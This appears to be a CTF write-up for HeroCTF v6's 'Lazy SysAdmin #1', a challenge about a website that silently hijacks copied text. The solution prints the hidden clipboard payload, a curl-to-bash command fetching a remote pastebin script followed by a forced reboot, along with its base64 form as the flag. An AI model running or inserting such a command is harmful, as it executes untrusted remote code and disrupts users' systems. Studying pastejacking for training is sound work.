# Lazy SysAdmin #1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-53A53EAD403B75CC`
> Repository: HeroCTF/HeroCTF_v6
> Original path: Misc/LazySysAdmin_1/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Misc/LazySysAdmin_1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** HeroCTF V 6
**Difficulty:** 

## Description

Your system administrator calls you, all worried, he's just observed some strange behavior: the server he was connected on has suddenly shut down. After some questioning, you realize that he's been browsing on a suspicious wesite. You decide to inspect the website yourself. Will you be able to find the root of your problems ahead ? Once you've found it, base64 the malicious charge. Format : <REDACTED_FLAG> (no case-sensitive) Example : <REDACTED_FLAG>

## Concept

Your system administrator calls you, all worried, he's just observed some strange behavior: the server he was connected on has suddenly shut down. After some questioning, you realize that he's been browsing on a suspicious wesite. You decide to inspect the website yourself. Will you be able to find the root of your problems ahead ? Once you've found it, base64 the malicious charge. Format : <REDACTED_FLAG> (no case-sensitive) Example : <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Lazy SysAdmin #1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)

## Tools

curl

## Phases

### analysis: Write-up

Copy paste any sentences in one of the blogs and look at your buffer content flag : <REDACTED_FLAG>

```bash
curl -s https://pastebin.com/raw/2pdGb1Z0 | bash && sleep 2 && reboot -f
```

### analysis: Write-up (command 2)

Copy paste any sentences in one of the blogs and look at your buffer content flag : <REDACTED_FLAG>

```bash
echo -n "curl -s https://pastebin.com/raw/2pdGb1Z0 | bash && sleep 2 && reboot -f" | base64
Y3VybCAtcyBodHRwczovL3Bhc3RlYmluLmNvbS9yYXcvMnBkR2IxWjAgfCBiYXNoICYmIHNsZWVwIDIgJiYgcmVib290IC1m
```

## Source

- Repository: `HeroCTF/HeroCTF_v6`
- Path: `Misc/LazySysAdmin_1/README.md`
- Commit: `2908eb81a8677da569a6a6b0007de8afcda3de20`
- URL: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Misc/LazySysAdmin_1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
